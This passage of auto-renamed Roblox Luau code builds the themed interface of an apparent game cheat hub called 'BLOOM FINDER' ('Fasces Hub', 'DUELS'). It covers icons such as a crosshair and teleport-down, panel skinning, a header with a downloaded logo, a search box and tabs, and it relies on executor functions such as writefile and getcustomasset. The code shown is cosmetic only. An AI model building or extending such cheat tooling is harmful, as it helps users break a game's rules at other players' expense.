				v1644(Frame2, 0.5, 0.5, 0.82, 0.13, -45)
			elseif p285 == "visual" then
				createFrame2(Frame2, 0.5, 0.5, 0.92, 0.56)
				v1644(Frame2, 0.5, 0.5, 0.26, 0.26, 0, true)
			elseif p285 == "keys" then
				createFrame2(Frame2, 0.5, 0.5, 0.8, 0.8, UDim.new(0.25, 0))
				v1644(Frame2, 0.5, 0.64, 0.38, 0.1)
				v1644(Frame2, 0.34, 0.38, 0.1, 0.1, 0, true)
				v1644(Frame2, 0.5, 0.38, 0.1, 0.1, 0, true)
				v1644(Frame2, 0.66, 0.38, 0.1, 0.1, 0, true)
			elseif p285 == "config" then
				v1644(Frame2, 0.32, 0.6, 0.13, 0.56)
				v1653(0.32, 0.3, 0.44, -90, 0.13)
				v1644(Frame2, 0.68, 0.4, 0.13, 0.56)
				v1653(0.68, 0.7, 0.44, 90, 0.13)
			elseif p285 == "settings" then
				local t77 = {
					0.32,
					0.68,
					0.46
				}

				for i, v in ipairs({
					0.2,
					0.5,
					0.8
				}) do
					v1644(Frame2, 0.5, v, 0.86, 0.09)
					v1644(Frame2, t77[i], v, 0.24, 0.24, 0, true)
				end
			elseif p285 == "tpdown" then
				v1644(Frame2, 0.5, 0.32, 0.13, 0.46)
				v1653(0.5, 0.56, 0.5, 90, 0.13)
				v1644(Frame2, 0.5, 0.9, 0.74, 0.13)
			elseif p285 == "layers" then
				v1644(Frame2, 0.5, 0.24, 0.82, 0.13)
				v1644(Frame2, 0.5, 0.5, 0.62, 0.13)
				v1644(Frame2, 0.5, 0.76, 0.42, 0.13)
			elseif p285 == "drop" then
				v1653(0.5, 0.34, 0.6, 90, 0.13)
				v1653(0.5, 0.66, 0.6, 90, 0.13)
			elseif p285 == "crosshair" then
				createFrame2(Frame2, 0.5, 0.5, 0.62, 0.62)
				v1644(Frame2, 0.5, 0.08, 0.13, 0.22)
				v1644(Frame2, 0.5, 0.92, 0.13, 0.22)
				v1644(Frame2, 0.08, 0.5, 0.22, 0.13)
				v1644(Frame2, 0.92, 0.5, 0.22, 0.13)
				v1644(Frame2, 0.5, 0.5, 0.16, 0.16, 0, true)
			elseif p285 == "gauge" then
				createFrame2(Frame2, 0.5, 0.55, 0.86, 0.86)
				v1644(Frame2, 0.62, 0.43, 0.38, 0.13, -40)
				v1644(Frame2, 0.5, 0.55, 0.2, 0.2, 0, true)
			elseif p285 == "lock" or p285 == "unlock" then
				createFrame2(Frame2, p285 == "lock" and 0.5 or 0.66, p285 == "lock" and 0.36 or 0.28, 0.46, 0.56)

				local _, v1658 = v1644(Frame2, 0.5, 0.68, 0.7, 0.48, 0, false, zIndex + 1)

				v1658.CornerRadius = UDim.new(0.2, 0)
			else
				v1644(Frame2, 0.5, 0.5, 0.3, 0.3, 0, true)
			end

			local function v1659()
				local color38 = Color3.new(1, 1, 1)
				local backgroundTransparency = 0

				pcall(function()
					local TextTransparency = p284.TextTransparency

					color38 = p284.TextColor3
					backgroundTransparency = TextTransparency
				end)

				for _, v in ipairs(t75) do
					v.BackgroundColor3 = color38
					v.BackgroundTransparency = backgroundTransparency
				end

				for _, v in ipairs(t76) do
					v.Color = color38
					v.Transparency = backgroundTransparency
				end
			end
			local function v1667()
				local Y = Frame2.AbsoluteSize.Y

				for _, v in ipairs(t76) do
					v.Thickness = math.max(1.2, Y * 0.11)
				end
			end

			v1659()
			v1667()
			v1566._iconConns = v1566._iconConns or setmetatable({}, {
				__mode = "k"
			})

			local v1671 = v1566._iconConns[p284] or {}

			for _, v in ipairs(v1671) do
				v:Disconnect()
			end

			v1566._iconConns[p284] = {
				p284:GetPropertyChangedSignal("TextColor3"):Connect(v1659),
				p284:GetPropertyChangedSignal("TextTransparency"):Connect(v1659)
			}
			Frame2:GetPropertyChangedSignal("AbsoluteSize"):Connect(v1667)

			return Frame2
		end
		t1._PepsiDrawIcon = v1566.drawIcon

		local t78 = {}
		local t79 = {
			accent = {
				Color3.fromRGB(0, 210, 255),
				Color3.fromRGB(88, 48, 128),
				Color3.fromRGB(0, 57, 166)
			},
			panel = {
				Color3.fromRGB(18, 18, 18),
				Color3.fromRGB(25, 25, 25),
				Color3.fromRGB(12, 12, 12),
				Color3.fromRGB(14, 12, 18),
				Color3.fromRGB(22, 14, 28)
			},
			hover = {
				Color3.fromRGB(28, 28, 34),
				Color3.fromRGB(30, 30, 30),
				Color3.fromRGB(40, 40, 40)
			},
			stroke = { Color3.fromRGB(40, 40, 48) },
			bg = {
				Color3.fromRGB(8, 8, 8),
				Color3.fromRGB(0, 0, 0)
			}
		}

		local function v1676(p314, p315)
			return math.abs(p314.R - p315.R) < 0.01 and math.abs(p314.G - p315.G) < 0.01 and math.abs(p314.B - p315.B) < 0.01
		end
		local function v1677(p316)
			for k, v in pairs(t79) do
				for _, v2 in ipairs(v) do
					if v1676(p316, v2) then
						return k
					end
				end
			end
		end
		local function v1682(p317)
			local Theme = v1566.Theme

			if p317 == "accent" then
				return Theme.Accent
			end

			if p317 == "panel" then
				return Theme.Panel
			end

			if p317 == "hover" then
				return Theme.Hover
			end

			if p317 == "stroke" then
				return Theme.Stroke
			end

			if p317 == "bg" then
				return Theme.Bg
			end
		end

		local t80 = {
			[Enum.Font.GothamBlack] = "Title",
			[Enum.Font.GothamBold] = "Bold",
			[Enum.Font.GothamSemibold] = "Bold",
			[Enum.Font.GothamMedium] = "Medium",
			[Enum.Font.Gotham] = "Medium"
		}

		local function v1685(p318)
			if not p318:IsA("ImageLabel") then
				return false
			end

			local Name = p318.Name

			return Name == "Background" or Name == "BG" or Name == "BGTransition" or Name == "PepsiBackground"
		end
		local function v1687(p319)
			for _, paint in ipairs(p319.paints) do
				if paint.inst.Parent then
					pcall(function()
						paint.inst[paint.prop] = v1682(paint.kind)
					end)
				end
			end
		end
		local function v1690(p320, p321)
			if v1685(p321) then
				p321.Visible = false
				p321:GetPropertyChangedSignal("Visible"):Connect(function()
					if p321.Visible then
						p321.Visible = false
					end
				end)

				return
			end

			if p321.Name == "BackgroundPicker" then
				p321.Visible = false

				return
			end

			local t81 = {}

			if p321:IsA("GuiObject") then
				t81[#t81 + 1] = "BackgroundColor3"
			end

			if p321:IsA("TextLabel") or p321:IsA("TextButton") or p321:IsA("TextBox") then
				t81[#t81 + 1] = "TextColor3"

				local v1692 = t80[p321.Font]

				if v1692 then
					pcall(function()
						p321.FontFace = v1566.Fonts[v1692]
					end)
				end
			end

			if p321:IsA("UIStroke") then
				t81[#t81 + 1] = "Color"
			end

			for _, v in ipairs(t81) do
				local ok, result = pcall(function()
					return p321[v]
				end)
				local v1697 = ok and typeof(result) == "Color3" and v1677(result)

				if v1697 == "bg" and (v ~= "BackgroundColor3" or not p321:IsA("Frame")) then
					v1697 = nil
				end

				if v1697 then
					p320.paints[#p320.paints + 1] = {
						inst = p321,
						prop = v,
						kind = v1697
					}
					pcall(function()
						p321[v] = v1682(v1697)
					end)
					p321:GetPropertyChangedSignal(v):Connect(function()
						local v1698 = v1677(p321[v])

						if v1698 and v1698 ~= "bg" then
							p321[v] = v1682(v1698)
						end
					end)
				end
			end
		end

		v1566.skinPanel = function(p322, p323)
			if not p322 or not p322:IsA("GuiObject") or t78[p322] then
				return
			end

			local v1699 = p323 or {}
			local t82 = {
				root = p322,
				paints = {}
			}

			t78[p322] = t82

			local Theme = v1566.Theme
			local radius = v1699.radius or 16

			p322.BackgroundColor3 = Theme.Bg
			p322.BackgroundTransparency = 0
			;(p322:FindFirstChildOfClass("UICorner") or v1566.new("UICorner", {
				Parent = p322
			})).CornerRadius = UDim.new(0, radius)
			v1566.new("UIGradient", {
				Name = "PepsiSkinLight",
				Rotation = 90,
				Parent = p322,
				Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(200, 200, 210))
			})

			for _, descendant in ipairs(p322:GetDescendants()) do
				v1690(t82, descendant)
			end

			p322.DescendantAdded:Connect(function(descendant)
				task.defer(v1690, t82, descendant)
			end)

			local UIStroke = p322:FindFirstChildOfClass("UIStroke") or v1566.new("UIStroke", {
				Parent = p322
			})

			UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			UIStroke.Color = Color3.new(1, 1, 1)
			UIStroke.Thickness = 1.5
			UIStroke.Transparency = 0
			UIStroke.Changed:Connect(function(p324)
				if p324 == "Color" then
					if UIStroke.Color ~= Color3.new(1, 1, 1) then
						UIStroke.Color = Color3.new(1, 1, 1)
					end
				end

				if p324 == "Transparency" and UIStroke.Transparency ~= 0 then
					UIStroke.Transparency = 0
				end
			end)
			t82.comet = v1566.new("UIGradient", {
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.75),
					NumberSequenceKeypoint.new(0.42, 0.55),
					NumberSequenceKeypoint.new(0.5, 0),
					NumberSequenceKeypoint.new(0.58, 0.55),
					NumberSequenceKeypoint.new(1, 0.75)
				}),
				Parent = UIStroke
			})
			t82.wash = v1566.new("Frame", {
				Name = "PepsiSkinWash",
				Size = UDim2.new(1, 0, 0, v1699.washH or 70),
				BackgroundColor3 = Theme.Accent,
				BorderSizePixel = 0,
				ZIndex = 1,
				Parent = p322
			}, {
				v1566.new("UICorner", {
					CornerRadius = UDim.new(0, radius)
				}),
				v1566.new("UIGradient", {
					Rotation = 90,
					Transparency = NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.8),
						NumberSequenceKeypoint.new(0.7, 0.95),
						NumberSequenceKeypoint.new(1, 1)
					})
				})
			})

			local v1706, v1707 = v1566.glow({
				Name = "PepsiSkinShadow",
				Parent = p322.Parent,
				Size = UDim2.fromOffset(10, 10),
				Radius = radius,
				Layers = 8,
				Spread = 3,
				Intensity = 0.45,
				ZIndex = math.max(0, p322.ZIndex - 1)
			})

			t82.glow = v1706
			t82.recolor = v1707
			v1706.AnchorPoint = Vector2.new(0.5, 0.5)

			if v1699.title then
				if v1699.title:IsA("TextLabel") then
					v1699.title.Text = string.upper(v1699.title.Text)
					pcall(function()
						v1699.title.FontFace = v1566.Fonts.Title
					end)
				end
			end

			local function v1708()
				local UIScale2 = p322:FindFirstChildOfClass("UIScale") or v1566.new("UIScale", {
					Name = "PepsiSkinPop",
					Parent = p322
				})

				if UIScale2.Name == "PepsiSkinPop" then
					UIScale2.Scale = 0.9
					v1566.tween(UIScale2, 0.4, {
						Scale = 1
					}, Enum.EasingStyle.Quint)
				else
					local Scale = UIScale2.Scale

					UIScale2.Scale = Scale * 0.9
					v1566.tween(UIScale2, 0.4, {
						Scale = Scale
					}, Enum.EasingStyle.Quint)
				end
			end

			p322:GetPropertyChangedSignal("Visible"):Connect(function()
				if p322.Visible then
					v1708()
				end
			end)
			t82.refresh = function()
				local Accent = v1566.Theme.Accent

				t82.comet.Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, Accent),
					ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
					ColorSequenceKeypoint.new(1, v1566.Theme.Blue)
				})
				t82.wash.BackgroundColor3 = Accent
				t82.recolor(Accent)
				p322.BackgroundColor3 = v1566.Theme.Bg
				v1687(t82)
			end
			t82.refresh()
		end
		t1._PepsiSkinPanel = v1566.skinPanel
		v1566.onAccent(function()
			for _, v in pairs(t78) do
				pcall(v.refresh)
			end
		end)
		v1558(function(p325)
			for k, v in pairs(t78) do
				if k.Parent then
					local Enabled = k.Visible and k.Parent:IsA("LayerCollector") and k.Parent.Enabled or k.Visible and not k.Parent:IsA("LayerCollector")

					v.glow.Visible = Enabled

					if Enabled then
						v.comet.Rotation = (v.comet.Rotation + 50 * p325) % 360

						local AbsolutePosition = k.AbsolutePosition
						local AbsoluteSize = k.AbsoluteSize

						v.glow.Position = UDim2.fromOffset(AbsolutePosition.X + AbsoluteSize.X / 2, AbsolutePosition.Y + AbsoluteSize.Y / 2)
						v.glow.Size = UDim2.fromOffset(AbsoluteSize.X + 48, AbsoluteSize.Y + 48)
					end
				else
					if v.glow then
						v.glow:Destroy()
					end

					t78[k] = nil
				end
			end
		end)
		v1566.styleKeyBox = function(p326, p327)
			p326.BackgroundColor3 = v1566.Theme.Element
			p326.BackgroundTransparency = 0

			local UIStroke = p326:FindFirstChildOfClass("UIStroke") or v1566.stroke(v1566.Theme.Stroke)

			UIStroke.Color = v1566.Theme.Stroke
			UIStroke.Transparency = 0
			UIStroke.Parent = p326

			if p327 then
				p327.FontFace = v1566.Fonts.Bold
				p327.TextColor3 = v1566.Theme.Text
			end

			return UIStroke
		end
		v1566.setKeyBoxListening = function(p328, p329, p330)
			local UIStroke = p328 and p328:FindFirstChildOfClass("UIStroke")

			if UIStroke then
				v1566.tween(UIStroke, 0.15, {
					Color = p330 and v1566.Theme.Accent or v1566.Theme.Stroke
				})
			end

			if p329 then
				v1566.tween(p329, 0.15, {
					TextColor3 = p330 and v1566.Theme.Accent or v1566.Theme.Text
				})
			end
		end
		v1566.hubStale = function()
			return v1557()
		end
		v1566.Debris = Debris

		local v1721 = t68
		local Theme = v1721.Theme
		local WINDOW = v1721.WINDOW

		Frame = v1721.new("Frame", {
			Name = "FUA8Main",
			ZIndex = 1000,
			Size = UDim2.fromOffset(WINDOW.X, WINDOW.Y),
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			Active = true,
			ClipsDescendants = false,
			Visible = true,
			Parent = p246
		})
		t1.PepsiOuterRef = Frame
		v1721.new("UIScale", {
			Name = "UserScale",
			Scale = v1554,
			Parent = Frame
		})
		Frame:GetPropertyChangedSignal("Size"):Connect(function()
			local uDim2 = UDim2.fromOffset(WINDOW.X, WINDOW.Y)

			if Frame.Size ~= uDim2 then
				Frame.Size = uDim2
			end
		end)

		local v1725, v1726 = v1721.glow({
			Name = "PepsiShadow",
			Parent = Frame,
			Size = UDim2.fromScale(1, 1),
			Radius = 20,
			Layers = 10,
			Spread = 3,
			Intensity = 0.5,
			ZIndex = 0
		})

		v1721.shadow = v1725

		local CanvasGroup = v1721.new("CanvasGroup", {
			Name = "Inner",
			Size = UDim2.fromScale(1, 1),
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			BackgroundColor3 = Theme.Bg,
			BorderSizePixel = 0,
			ZIndex = 1,
			Parent = Frame
		}, { v1721.corner(20) })

		UIScale = v1721.new("UIScale", {
			Name = "PanelPop",
			Scale = 1,
			Parent = CanvasGroup
		})

		local Frame2 = v1721.new("Frame", {
			Name = "PepsiBorder",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 5,
			Parent = Frame
		}, { v1721.corner(20) })
		local v1729 = v1721.stroke(Color3.new(1, 1, 1), 1.5, 0)

		v1729.Parent = Frame2

		local UIGradient = v1721.new("UIGradient", {
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.78),
				NumberSequenceKeypoint.new(0.42, 0.6),
				NumberSequenceKeypoint.new(0.5, 0),
				NumberSequenceKeypoint.new(0.58, 0.6),
				NumberSequenceKeypoint.new(1, 0.78)
			}),
			Parent = v1729
		})

		v1721.border = Frame2
		v1721.new("ImageLabel", {
			Name = "BackgroundImage",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Image = "",
			ImageTransparency = 1,
			Visible = false,
			ZIndex = 0,
			Parent = CanvasGroup
		})

		local Frame3 = v1721.new("Frame", {
			Name = "Aurora",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 1,
			Parent = CanvasGroup
		})
		local t83 = {}

		for i, v in ipairs({
			{
				size = 260,
				x = 0.15,
				y = 0.1,
				accent = true
			},
			{
				size = 300,
				x = 0.95,
				y = 0.55,
				accent = false
			},
			{
				size = 220,
				x = 0.3,
				y = 0.95,
				accent = true
			}
		}) do
			local v1735, v1736 = v1721.glow({
				Parent = Frame3,
				Size = UDim2.fromOffset(v.size, v.size),
				Position = UDim2.fromScale(v.x, v.y),
				Radius = v.size / 2,
				Layers = 12,
				Spread = 8,
				Intensity = 0.22,
				ZIndex = 1
			})

			t83[i] = {
				g = v1735,
				recolor = v1736,
				def = v
			}
		end

		v1721.onAccent(function()
			for _, v in ipairs(t83) do
				local recolor = v.recolor
				local Accent = v.def.accent and Theme.Accent

				recolor(Accent or Theme.Blue)
			end
		end)
		task.spawn(function()
			while Frame3.Parent and not v1557() do
				for _, v in ipairs(t83) do
					local def = v.def

					v1721.tween(v.g, 6, {
						Position = UDim2.fromScale(math.clamp(def.x + (math.random() - 0.5) * 0.5, -0.1, 1.1), math.clamp(def.y + (math.random() - 0.5) * 0.5, -0.1, 1.1))
					}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut)
				end

				task.wait(6)
			end
		end)

		local Frame4 = v1721.new("Frame", {
			Name = "DotGrid",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 1,
			Parent = CanvasGroup
		})

		for i = 0, math.floor((WINDOW.X - 12) / 24) do
			for i2 = 0, math.floor((WINDOW.Y - 12) / 24) do
				v1721.new("Frame", {
					Size = UDim2.fromOffset(2, 2),
					Position = UDim2.fromOffset(6 + i * 24, 6 + i2 * 24),
					BackgroundColor3 = Color3.new(1, 1, 1),
					BackgroundTransparency = 0.95,
					BorderSizePixel = 0,
					Parent = Frame4
				})
			end
		end

		v1721.onAccent(function()
			UIGradient.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Theme.Accent),
				ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
				ColorSequenceKeypoint.new(1, Theme.Blue)
			})
			v1726(Theme.Accent)
		end)

		local Frame5 = v1721.new("Frame", {
			Name = "Header",
			Size = UDim2.new(1, 0, 0, 58),
			BackgroundTransparency = 1,
			ZIndex = 2,
			Parent = CanvasGroup
		})
		local v1748, v1749 = v1721.glow({
			Parent = Frame5,
			Size = UDim2.fromOffset(52, 52),
			Position = UDim2.fromOffset(36, 30),
			Radius = 26,
			Layers = 7,
			Spread = 2,
			Intensity = 0.75,
			ZIndex = 2
		})
		local Frame6 = v1721.new("Frame", {
			Name = "LogoRing",
			Size = UDim2.fromOffset(52, 52),
			Position = UDim2.fromOffset(10, 4),
			BackgroundColor3 = Color3.new(1, 1, 1),
			ZIndex = 3,
			Parent = Frame5
		}, { v1721.corner(26) })
		local UIGradient2 = v1721.new("UIGradient", {
			Rotation = 45,
			Parent = Frame6
		})
		local Frame7 = v1721.new("Frame", {
			Size = UDim2.new(1, -4, 1, -4),
			Position = UDim2.fromOffset(2, 2),
			BackgroundColor3 = Theme.Bg,
			ZIndex = 3,
			Parent = Frame6
		}, { v1721.corner(24) })

		v1721.new("ImageLabel", {
			Name = "ZLHeaderLogo",
			Size = UDim2.new(1, -4, 1, -4),
			Position = UDim2.fromOffset(2, 2),
			BackgroundTransparency = 1,
			Image = v1721.LOGO,
			ScaleType = Enum.ScaleType.Fit,
			ZIndex = 4,
			Parent = Frame7
		}, { v1721.corner(22) })
		v1721.logoRing = Frame6

		local ZLHeaderLogo = Frame7:FindFirstChild("ZLHeaderLogo")
		local v1754 = v1721.text({
			Name = "ZLMonogram",
			Text = "FH",
			FontFace = v1721.Fonts.Title,
			TextSize = 16,
			TextColor3 = Theme.Accent,
			TextXAlignment = Enum.TextXAlignment.Center,
			Size = UDim2.fromScale(1, 1),
			ZIndex = 5,
			Parent = Frame7
		})

		task.spawn(function()
			local v1755 = t1.resolveZLLogo()

			if not v1755 then
				warn("[BLOOM FINDER] Logo download failed or request/writefile/getcustomasset is unavailable. Keeping FH placeholder.")

				return
			end

			local function v1756()
				return ZLHeaderLogo.Parent and not v1557()
			end
			local function v1757()
				if v1754.Parent then
					v1754.Visible = not ZLHeaderLogo.IsLoaded
				end
			end

			local connection = ZLHeaderLogo:GetPropertyChangedSignal("IsLoaded"):Connect(v1757)

			table.insert(t67, connection)

			for _, v in ipairs({ v1755 }) do
				if not v1756() then
					return
				end

				ZLHeaderLogo.Image = v
				v1757()

				local v1761 = os.clock() + 12

				while v1756() and not ZLHeaderLogo.IsLoaded and os.clock() < v1761 do
					task.wait(0.1)
				end

				if not v1756() then
					return
				end

				v1757()

				if not ZLHeaderLogo.IsLoaded then
					continue
				end

				v1721.LOGO = v
				t1.zlLogoAsset = v

				return
			end

			warn("[BLOOM FINDER] Downloaded logo could not be displayed from Fasces_Hub_e06cxv.png.")
		end)

		local orbitDots = {}

		for i = 1, 3 do
			orbitDots[i] = v1721.new("Frame", {
				Size = UDim2.fromOffset(4, 4),
				AnchorPoint = Vector2.new(0.5, 0.5),
				BackgroundColor3 = i == 2 and Color3.new(1, 1, 1) or Theme.Accent,
				BorderSizePixel = 0,
				ZIndex = 5,
				Parent = Frame5
			}, { v1721.corner(2) })
		end

		v1721.onAccent(function()
			orbitDots[1].BackgroundColor3 = Theme.Accent
			orbitDots[3].BackgroundColor3 = Theme.Accent
		end)
		v1721.orbitDots = orbitDots

		local Frame8 = v1721.new("Frame", {
			Name = "Brand",
			Size = UDim2.new(1, -160, 1, 0),
			Position = UDim2.fromOffset(72, 0),
			BackgroundTransparency = 1,
			ZIndex = 3,
			Parent = Frame5
		})
		local v1765 = v1721.text({
			Name = "PepsiHeaderBrand",
			Text = "BLOOM FINDER",
			FontFace = v1721.Fonts.Title,
			TextSize = 14,
			Size = UDim2.new(1, 0, 0, 22),
			Position = UDim2.fromOffset(0, 11),
			ZIndex = 3,
			Parent = Frame8
		})
		local UIGradient3 = v1721.new("UIGradient", {
			Rotation = 90,
			Parent = v1765
		})
		local v1767 = v1721.text({
			Text = "BLOOM FINDER",
			FontFace = v1721.Fonts.Title,
			TextSize = 14,
			TextColor3 = Color3.new(1, 1, 1),
			Size = UDim2.fromScale(1, 1),
			ZIndex = 3,
			Parent = v1765
		})
		local UIGradient4 = v1721.new("UIGradient", {
			Rotation = 20,
			Offset = Vector2.new(-1, 0),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.42, 1),
				NumberSequenceKeypoint.new(0.5, 0),
				NumberSequenceKeypoint.new(0.58, 1),
				NumberSequenceKeypoint.new(1, 1)
			}),
			Parent = v1767
		})

		task.spawn(function()
			while v1767.Parent and not v1557() do
				UIGradient4.Offset = Vector2.new(-1, 0)
				v1721.tween(UIGradient4, 1.1, {
					Offset = Vector2.new(1, 0)
				}, Enum.EasingStyle.Sine).Completed:Wait()
				task.wait(3)
			end
		end)
		v1721.brandLine = v1721.text({
			Name = "PepsiHeaderSub",
			Text = "DUELS",
			FontFace = v1721.Fonts.Bold,
			TextSize = 10,
			Size = UDim2.new(1, 0, 0, 12),
			Position = UDim2.fromOffset(1, 34),
			ZIndex = 3,
			Parent = Frame8
		})
		v1721.onAccent(function()
			v1749(Theme.Accent)
			UIGradient2.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Theme.Accent),
				ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
				ColorSequenceKeypoint.new(1, Theme.Blue)
			})
			UIGradient3.Color = ColorSequence.new(Color3.new(1, 1, 1), v1721.lighter(Theme.Accent, 0.35))
			v1721.brandLine.TextColor3 = Theme.Accent
		end)

		local function v1769(p331, p332)
			local v1770 = v1721.text({
				Class = "TextButton",
				Name = p331,
				Text = "",
				TextXAlignment = Enum.TextXAlignment.Center,
				BackgroundTransparency = 0,
				BackgroundColor3 = Theme.Element,
				AutoButtonColor = false,
				Size = UDim2.fromOffset(32, 32),
				Position = UDim2.new(1, p332, 0, 13),
				ZIndex = 8,
				Parent = Frame5
			}, { v1721.corner(10) })
			local v1771 = v1721.stroke(Theme.Stroke)

			v1771.Parent = v1770
			v1770.MouseEnter:Connect(function()
				v1721.tween(v1770, 0.15, {
					BackgroundColor3 = Theme.Hover
				})
				v1721.tween(v1771, 0.15, {
					Color = Theme.Accent
				})
			end)
			v1770.MouseLeave:Connect(function()
				v1721.tween(v1770, 0.15, {
					BackgroundColor3 = Theme.Element
				})
				v1721.tween(v1771, 0.15, {
					Color = Theme.Stroke
				})
			end)

			return v1770
		end

		local Minimize = v1769("Minimize", -46)

		v1721.new("Frame", {
			Size = UDim2.fromOffset(12, 2),
			Position = UDim2.fromScale(0.5, 0.5),
			AnchorPoint = Vector2.new(0.5, 0.5),
			BackgroundColor3 = Theme.Text,
			BorderSizePixel = 0,
			ZIndex = 9,
			Parent = Minimize
		}, { v1721.corner(1) })

		local SearchButton = v1769("SearchButton", -84)
		local Frame9 = v1721.new("Frame", {
			Size = UDim2.fromOffset(10, 10),
			Position = UDim2.fromOffset(9, 8),
			BackgroundTransparency = 1,
			ZIndex = 9,
			Parent = SearchButton
		}, { v1721.corner(5) })

		v1721.stroke(Theme.Text, 2).Parent = Frame9
		v1721.new("Frame", {
			Size = UDim2.fromOffset(6, 2),
			Position = UDim2.fromOffset(18, 21),
			Rotation = 45,
			BackgroundColor3 = Theme.Text,
			BorderSizePixel = 0,
			ZIndex = 9,
			Parent = SearchButton
		})

		local Frame10 = v1721.new("Frame", {
			Name = "Search",
			Size = UDim2.new(1, -160, 0, 32),
			Position = UDim2.fromOffset(72, 13),
			BackgroundColor3 = Theme.Element,
			Visible = false,
			ZIndex = 7,
			Parent = Frame5
		}, { v1721.corner(16) })
		local v1776 = v1721.stroke(Theme.Accent)

		v1776.Parent = Frame10

		local UIScale2 = v1721.new("UIScale", {
			Scale = 1,
			Parent = Frame10
		})
		local v1778 = v1721.text({
			Class = "TextBox",
			Name = "SearchBox",
			Text = "",
			PlaceholderText = "Search features...",
			ClearTextOnFocus = false,
			FontFace = v1721.Fonts.Medium,
			TextSize = 12,
			PlaceholderColor3 = Theme.Muted,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Size = UDim2.new(1, -24, 1, 0),
			Position = UDim2.fromOffset(14, 0),
			ZIndex = 8,
			Parent = Frame10
		})

		v1721.onAccent(function()
			v1776.Color = Theme.Accent
		end)

		local u1779 = false

		local function v1780(p333)
			u1779 = p333

			if p333 then
				Frame10.Visible = true
				UIScale2.Scale = 0.9
				v1721.tween(UIScale2, 0.25, {
					Scale = 1
				}, Enum.EasingStyle.Quint)
				v1721.tween(Frame8, 0.2, {
					Position = UDim2.fromOffset(40, 0)
				})
				Frame8.Visible = false
				v1778:CaptureFocus()
			else
				v1778.Text = ""
				Frame10.Visible = false
				Frame8.Visible = true
				Frame8.Position = UDim2.fromOffset(72, 0)
			end
		end

		SearchButton.MouseButton1Click:Connect(function()
			v1721.playClick(1)
			v1780(not u1779)
		end)
		v1778.FocusLost:Connect(function()
			if v1778.Text == "" then
				v1780(false)
			end
		end)
		v1778:GetPropertyChangedSignal("Text"):Connect(function()
			if v1721.applySearch then
				pcall(v1721.applySearch, v1778.Text)
			end
		end)
		v1721.searchFrame = Frame10
		v1721.new("Frame", {
			Name = "PepsiWordmarkBanner",
			Size = UDim2.fromOffset(1, 1),
			BackgroundTransparency = 1,
			Visible = false,
			Parent = Frame5
		})

		local Frame11 = v1721.new("Frame", {
			Name = "TabStrip",
			Size = UDim2.new(1, -20, 0, 52),
			Position = UDim2.fromOffset(10, 60),
			BackgroundColor3 = Theme.Panel,
			BackgroundTransparency = 0.15,
			ZIndex = 2,
			Parent = CanvasGroup
		}, {
			v1721.corner(16),
			v1721.padding(4)
		})

		v1721.stroke(Theme.Stroke).Parent = Frame11

		local Frame12 = v1721.new("Frame", {
			Name = "Pill",
			Size = UDim2.new(0.25, 0, 1, 0),
			BackgroundColor3 = Theme.Accent,
			ZIndex = 2,
			Parent = Frame11
		}, {
			v1721.corner(12),
			v1721.new("UIGradient", {
				Rotation = 90,
				Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(170, 170, 175))
			})
		})
		local v1783 = v1721.stroke(Theme.Accent, 1, 0.1)

		v1783.Parent = Frame12

		local Frame13 = v1721.new("Frame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = Color3.new(1, 1, 1),
			BackgroundTransparency = 0.55,
			BorderSizePixel = 0,
			ZIndex = 2,
			Parent = Frame12
		}, { v1721.corner(12) })
		local UIGradient5 = v1721.new("UIGradient", {
			Rotation = 15,
			Offset = Vector2.new(-1, 0),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.4, 1),
				NumberSequenceKeypoint.new(0.5, 0),
				NumberSequenceKeypoint.new(0.6, 1),
				NumberSequenceKeypoint.new(1, 1)
			}),
			Parent = Frame13
		})
		local v1786, v1787 = v1721.glow({
			Parent = Frame11,
			Size = UDim2.new(0.25, -4, 1, -4),
			Position = UDim2.new(0.125, 0, 0.5, 0),
			Radius = 12,
			Layers = 5,
			Spread = 2,
			Intensity = 0.6,
			ZIndex = 1
		})

		v1721.onAccent(function()
			Frame12.BackgroundColor3 = Theme.Accent
			v1783.Color = v1721.lighter(Theme.Accent, 0.4)
			v1787(Theme.Accent)
		end)
		task.spawn(function()
			while Frame13.Parent and not v1557() do
				UIGradient5.Offset = Vector2.new(-1, 0)
				v1721.tween(UIGradient5, 0.9, {
					Offset = Vector2.new(1, 0)
				}, Enum.EasingStyle.Sine).Completed:Wait()
				task.wait(2.4)
			end
		end)
		v1721.indicator = Frame12
		v1721.pillGlow = v1786
		v1721.tabButtonsHolder = v1721.new("Frame", {
			Name = "Buttons",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			ZIndex = 3,
			Parent = Frame11
		}, { v1721.list(0, true) })
		v1721.pageTitle = v1721.text({
			Text = "",
			Visible = false,
			Parent = Frame5
		})
		v1721.pageDesc = v1721.text({
			Text = "",
			Visible = false,
			Parent = Frame5
		})

		local Frame14 = v1721.new("Frame", {
			Name = "Pages",
			Size = UDim2.new(1, 0, 1, -158),
